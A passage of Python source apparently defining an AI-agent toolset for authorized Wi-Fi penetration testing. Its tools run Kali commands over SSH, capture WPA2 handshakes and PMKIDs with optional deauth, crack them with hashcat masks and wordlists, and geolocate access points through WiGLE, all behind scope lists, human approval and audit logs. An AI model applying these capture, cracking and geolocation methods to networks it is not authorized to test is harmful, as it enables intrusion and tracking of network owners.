        bssid = (args.get("bssid") or "").strip()
        if not _is_bssid(bssid):
            return json.dumps({"error": "give a BSSID AA:BB:CC:DD:EE:FF to locate.", "run_id": run_id})
        ok_auth, why = _wifi_authorized(bssid, "")
        if not ok_auth:
            _audit(ctx, {"ts": time.time(), "run_id": run_id, "session": session_id, "event": "wifi_locate",
                         "bssid": bssid, "mode": "blocked", "reason": why})
            return json.dumps({"error": f"Out of wifi-scope — not looked up. {why} (geolocation is for "
                               "authorized targets only).", "run_id": run_id})
        if _external_mode(ctx) == "off":
            return json.dumps({"error": "external-data mode is 'off' (offline) — wifi_locate needs an online "
                               "lookup. Use it only in an authorized, online engagement (cve/full mode).",
                               "run_id": run_id})
        name, token = _wigle_creds(ctx)
        if not (name and token):
            return json.dumps({"error": "WiGLE API credentials not set. Put WIGLE_API_NAME + WIGLE_API_TOKEN "
                               "(or WIGLE_API_KEY='name:token') in env/config — get them free at wigle.net "
                               "(Account → Show my token).", "run_id": run_id})
        try:
            data = _wigle_lookup(name, token, bssid)
        except urllib.error.HTTPError as he:
            hint = {401: "bad WiGLE credentials", 429: "WiGLE rate/quota limit reached"}.get(he.code,
                                                                                             f"HTTP {he.code}")
            return json.dumps({"error": f"WiGLE lookup failed: {hint}.", "run_id": run_id})
        except Exception as ne:
            return json.dumps({"error": f"WiGLE lookup error: {ne}", "run_id": run_id})
        results = [r for r in (data.get("results") or []) if r.get("trilat") is not None]
        record = {"run_id": run_id, "session_id": session_id, "event": "wifi_locate", "bssid": bssid,
                  "runs_on": "💻 Mac host → WiGLE API", "source": "wigle", "found": bool(results),
                  "ts": time.time()}
        if results:
            r = results[0]
            lat, lon = r.get("trilat"), r.get("trilong")
            record.update({"lat": lat, "lon": lon, "observed_essid": r.get("ssid"),
                           "last_seen": r.get("lastupdt"),
                           "map_url": f"https://www.openstreetmap.org/?mlat={lat}&mlon={lon}#map=18/{lat}/{lon}"})
        else:
            record["message"] = "BSSID not present in WiGLE's database (never wardriven, or too new)."
        _save_artifact(ctx, session_id, record)
        _audit(ctx, {"ts": record["ts"], "run_id": run_id, "session_id": session_id, "event": "wifi_locate",
                     "bssid": bssid, "found": bool(results)})
        return json.dumps(record, ensure_ascii=False)
    except Exception as exc:
        return json.dumps({"error": str(exc), "run_id": run_id})


# ---- registration --------------------------------------------------------------------------

def register(ctx):
    ctx.register_tool(name="wifi_mitm", toolset="aunda", schema=_mitm.SCHEMA,
                      handler=lambda args, **kw: wifi_mitm(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_run", toolset="aunda",
        schema={"name": "aunda_vm_run",
                "description": "Run ANY command in the Parallels Kali VM (full Kali CLI toolset) over SSH — the VM-only backend that replaces docker exec. Enforces the in-scope host allowlist (out-of-scope is blocked), logs every attempt to the audit trail, and gates every command with human approval on the Mac. By default the first command unlocks auto-approve once via Hermes' sudo-password prompt (type the Mac password in Hermes), then later commands run without re-prompting for a time window; declining falls back to per-command approval. Auto-approve skips only the prompt — scope + audit always apply. Fails closed with a clear message if the VM is unreachable (SSH not enabled). No automatic retry after denial or a transport failure.",
                "parameters": {"type": "object", "properties": {
                    "command": {"type": "string"},
                    "target": {"type": "string"},
                    "explanation": {"type": "string"},
                    "timeout": {"type": "integer", "minimum": 1, "maximum": 3600, "default": 300}},
                    "required": ["command", "target", "explanation"],
                    "additionalProperties": False}},
        handler=lambda args, **kw: run_command(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_up", toolset="aunda",
        schema={"name": "aunda_vm_up",
                "description": "Start the Parallels Kali VM (prlctl start) so pentest commands can run, and report whether SSH into it works. Safe to call when it is already running. No approval prompt.",
                "parameters": {"type": "object", "properties": {}, "additionalProperties": False}},
        handler=lambda args, **kw: up(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_down", toolset="aunda",
        schema={"name": "aunda_vm_down",
                "description": "Stop the Parallels Kali VM (prlctl stop) when the engagement is done. Safe to call when it is already stopped. No approval prompt.",
                "parameters": {"type": "object", "properties": {}, "additionalProperties": False}},
        handler=lambda args, **kw: down(ctx, args, **kw))
    ctx.register_tool(
        name="aunda_vm_status", toolset="aunda",
        schema={"name": "aunda_vm_status",
                "description": "Report the Parallels Kali VM state (prlctl status), whether SSH is reachable, auto-approve time left, and the latest 20 command records for this session.",
                "parameters": {"type": "object", "properties": {}, "additionalProperties": False}},
        handler=lambda args, **kw: status(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_scope", toolset="aunda",
        schema={"name": "wifi_scope",
                "description": "Manage the AUTHORIZED wireless-target allowlist (~/.aunda/wifi-scope): 'status' lists it, 'add'/'remove' a target (an ESSID or a BSSID AA:BB:CC:DD:EE:FF), 'clear' empties it. wifi_capture refuses any AP that is not in this list, and an EMPTY list authorizes nothing (fail-closed). 'add' GRANTS authorization and so needs fresh human approval every time — the model cannot self-authorize a target; if the human declines, it is not added. Put only networks you own or have written authorization to test.",
                "parameters": {"type": "object", "properties": {
                    "action": {"type": "string", "enum": ["status", "add", "remove", "clear"], "default": "status"},
                    "target": {"type": "string", "description": "ESSID or BSSID (required for add/remove)"}},
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_scope(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_scan", toolset="aunda",
        schema={"name": "wifi_scan",
                "description": "Scan the air and return nearby Wi-Fi access points as a PICKABLE list, so the operator never has to hand-type an ESSID or BSSID (and you never trust a typed 'Name:MAC'). Use this FIRST when the user wants to pick a target by name: run wifi_scan, show the returned `options` to the user as a choice (e.g. 'Which one? Jpn_5.G / Jpn_2.4G / Japan'), and on their pick call wifi_scope(action='add', target=<the chosen essid or bssid>) — which asks them to confirm they are authorized — then wifi_capture with that BSSID. Passive discovery only (no target, no deauth), so it needs no approval; it is audited. Each option has essid (or '(hidden)'), bssid, channel, power (dBm, nearer 0 = closer; list is strongest-first), privacy, and in_scope (already authorized?). A hidden-ESSID AP is still selectable by its bssid.",
                "parameters": {"type": "object", "properties": {
                    "duration": {"type": "integer", "minimum": 10, "maximum": 60, "default": 15, "description": "seconds to scan (longer = catches more/weaker APs)"}},
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_scan(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_capture", toolset="aunda",
        schema={"name": "wifi_capture",
                "description": "Capture a WPA/WPA2 handshake or PMKID from an AUTHORIZED access point, in the Parallels Kali VM over the passed-through USB adapter. The target BSSID (or ESSID) MUST be in wifi-scope or it is refused; every run needs human approval on the Mac and is audited. Enables monitor mode, auto-detects the channel if omitted, captures for `duration` seconds (bounded, self-terminating), then restores the adapter. `deauth` (default false) sends a few deauth frames to speed the handshake and ALWAYS requires fresh approval — use only against an AP you are authorized to disrupt. Returns whether a handshake/PMKID was captured and the VM-side file paths for wifi_crack. It first probes to confirm the BSSID is actually on air: if the address is not seen it returns an error with `bssid_seen_on_air=false` (verify the SSID→BSSID mapping with a scan — do NOT retry with deauth), and it reports the `observed_essid` the BSSID really broadcasts so you can tell a name from an address. If you pass `essid` and no valid `bssid`, it SCANS and resolves the ESSID to its real BSSID + channel itself (the right way — never hand-type a MAC); if the ESSID maps to several BSSIDs (e.g. 2.4/5 GHz radios) it returns them under `resolved` and you pick one.",
                "parameters": {"type": "object", "properties": {
                    "action": {"type": "string", "enum": ["start", "status", "cancel"], "default": "start", "description": "start a capture (default) | poll it | stop it. Capture runs DETACHED in the VM so it never stalls the gateway; action='start' returns a run_id (and a fast result if it finishes within initial_wait), then poll with action='status'"},
                    "run_id": {"type": "string", "description": "the id from action='start' (required for status/cancel)"},
                    "initial_wait": {"type": "integer", "minimum": 0, "maximum": 120, "default": 20, "description": "seconds to wait in the start call for a fast finish before returning 'capturing'"},
                    "method": {"type": "string", "enum": ["handshake", "pmkid"], "default": "handshake", "description": "handshake observes a WPA2-PSK client connection/reconnect. pmkid makes bounded active requests without a pre-existing client; requires backend controls to disable disassociation/rogue-client responses and a valid exact-target BPF filter. Support depends on AP/security; PMF alone does not determine PMKID availability. A connected adapter, unsupported backend or missing filter stops the job. Agree on the method before starting; never escalate automatically."},
                    "bssid": {"type": "string", "description": "target AP MAC AA:BB:CC:DD:EE:FF (must be in wifi-scope). Optional IF you pass `essid` — then the tool resolves the BSSID by scanning. A user-typed 'Name:MAC' is not proof of the real BSSID"},
                    "essid": {"type": "string", "description": "target network name; must be in wifi-scope. If given without a valid bssid, the tool scans and resolves it to the real BSSID + channel"},
                    "channel": {"type": "integer", "description": "AP channel; omit to auto-detect"},
                    "duration": {"type": "integer", "minimum": 15, "maximum": 600, "default": 90, "description": "capture seconds"},
                    "deauth": {"type": "boolean", "default": False, "description": "handshake method only: send deauth frames to force a connected client to reconnect (disruptive; needs fresh approval)"},
                    "client": {"type": "string", "description": "optional specific client MAC to deauth (default: broadcast)"}},
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_capture(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_crack", toolset="aunda",
        schema={"name": "wifi_crack",
                "description": "Authorized WPA2-PSK offline testing only. First ask what the user remembers: total length, character types, literal prefix/suffix and relevant words; accept unknown answers. Call advise with those hints and the verified capture, show the returned plan_id/start_args, real benchmark/ETA and budget, then wait for the next user confirmation before start. Default backend mac; default total budget 1800 seconds. No benchmark means do not launch. No automatic deauth, backend switches, runtime installation, time extensions or unbounded brute force. status/cancel need run_id and backend, not capture. Only selected candidates are tested; not found is not proof of security.",
                "parameters": {"type": "object", "properties": {
                    "action": {"type": "string", "enum": ["start", "status", "cancel", "methods", "advise"], "default": "start", "description": "start a job | poll it | stop it | 'methods' = benchmark the backend and list each method with its predicted ETA | 'advise' = turn clarifying answers (`hints`) into a narrowed attack (mask/wordlist) + its ETA. BEST PRACTICE: ask the user what they know, call 'advise', confirm, then 'start' with what it returns"},
                    "hints": {"type": "object", "description": "for action='advise' — what the user knows: {length | length_min,length_max; charset: subset of ['digit','lower','upper','symbol']; prefix; suffix; words: [context words]; is_phone_th; brand}. More hints => smaller keyspace/ETA", "properties": {
                        "length": {"type": "integer"}, "length_min": {"type": "integer"}, "length_max": {"type": "integer"},
                        "charset": {"type": "array", "items": {"type": "string", "enum": ["digit", "lower", "upper", "symbol"]}},
                        "prefix": {"type": "string"}, "suffix": {"type": "string"},
                        "words": {"type": "array", "items": {"type": "string"}},
                        "is_phone_th": {"type": "boolean"}, "brand": {"type": "string"}}},
                    "backend": {"type": "string", "enum": ["vm", "mac"], "default": "mac", "description": "where to crack: 'vm' = Kali VM CPU if verified available; 'mac' = the Mac host GPU (default) via hashcat's Metal backend (far faster). Capture still happens in the VM; backend='mac' copies the capture out of the VM and cracks it locally. Ask the user which they want"},
                    "run_id": {"type": "string", "description": "the id from action='start' (required for status/cancel)"},
                    "capture": {"type": "string", "description": "path to the .cap or .22000 (from wifi_capture); a VM path for backend='vm' (and for 'mac', copied out of the VM unless capture_is_local). Required for start"},
                    "capture_is_local": {"type": "boolean", "default": False, "description": "backend='mac' only: the capture path is already on the Mac, so do not copy it from the VM"},
                    "capture_sha256": {"type": "string", "description": "Evidence fingerprint returned by advise. Preserve exactly in start_args; changed evidence requires fresh advice and confirmation."},
                    "attack": {"type": "string", "enum": ["auto", "wordlist", "rules", "mask", "combinator"], "default": "auto", "description": "auto staged plan | single mode"},
                    "essid": {"type": "string", "description": "the target network name — seeds the auto 'essid_seed' phase (base words from the name, mutated by rules). Optional; that phase is skipped if omitted"},
                    "wordlist": {"type": "string", "description": "VM path to the wordlist (default ~/wordlists/rockyou.txt); for wordlist/rules/combinator/auto"},
                    "rule": {"type": "string", "description": "VM path to a hashcat rule file (default /usr/share/hashcat/rules/best64.rule); for attack='rules' and the auto 'rules'/'essid_seed' phases"},
                    "mask": {"type": "string", "description": "hashcat mask for attack='mask', e.g. '?d?d?d?d?d?d?d?d', 'Jpn?l?l?l?d?d', or '?1?1?1?1?1?1?1?1' with mask_charset"},
                    "mask_charset": {"type": "string", "description": "custom charset #1 for attack='mask' (used as ?1 in the mask), e.g. '?l?d' for lowercase+digits"},
                    "words": {"type": "array", "items": {"type": "string"}, "description": "extra seed words (owner/company/address/years) added to the essid_seed phase; also accepts a comma/newline string"},
                    "digit_len": {"type": "integer", "minimum": 8, "maximum": 16, "description": "force the auto 'digits' phase to just this length (floored at 8 — WPA2 minimum). Omit to try 8, 9 and 10"},
                    "phase_order": {"anyOf": [{"type": "string"}, {"type": "array", "items": {"type": "string"}}], "description": "override the auto phase order; tokens: wordlist, rules, essid_seed, digits, phone_th, vendor, lower, loweralnum, mixed9, combinator (e.g. 'wordlist,rules,essid_seed,digits,phone_th,mixed9')"},
                    "max_runtime": {"type": "integer", "minimum": 0, "default": 1800, "description": "max TOTAL seconds; default 1800 (30 minutes); explicit 0 = unlimited and needs user confirmation. Cancel anytime with action='cancel'"},
                    "phase_runtime": {"type": "integer", "minimum": 0, "default": 600, "description": "per-phase cap in seconds (0 = none); keeps a staged/unlimited run progressing"},
                    "initial_wait": {"type": "integer", "minimum": 0, "maximum": 120, "default": 15, "description": "seconds to wait in the start call to catch an instant hit before returning 'running'"}},
                    "required": [],
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_crack(ctx, args, **kw))
    ctx.register_tool(
        name="wifi_locate", toolset="aunda",
        schema={"name": "wifi_locate",
                "description": "Geolocate an AUTHORIZED access point by its BSSID using the WiGLE wardriving database. The BSSID MUST already be in wifi-scope (same gate as wifi_capture) — this cannot locate an arbitrary MAC, which keeps it a recon aid for your own/authorized targets, not a people-tracking tool. Honours the external-data mode (refuses in 'off'/offline). Needs WiGLE API credentials (WIGLE_API_NAME + WIGLE_API_TOKEN, or WIGLE_API_KEY='name:token', in env/config; free at wigle.net). Returns latitude/longitude, the ESSID WiGLE last saw, and an OpenStreetMap link — or a clear reason it could not (out of scope, offline mode, no creds, or BSSID not in the database). Audited like every other wifi action.",
                "parameters": {"type": "object", "properties": {
                    "bssid": {"type": "string", "description": "target AP MAC AA:BB:CC:DD:EE:FF; must be in wifi-scope"}},
                    "required": ["bssid"],
                    "additionalProperties": False}},
        handler=lambda args, **kw: wifi_locate(ctx, args, **kw))
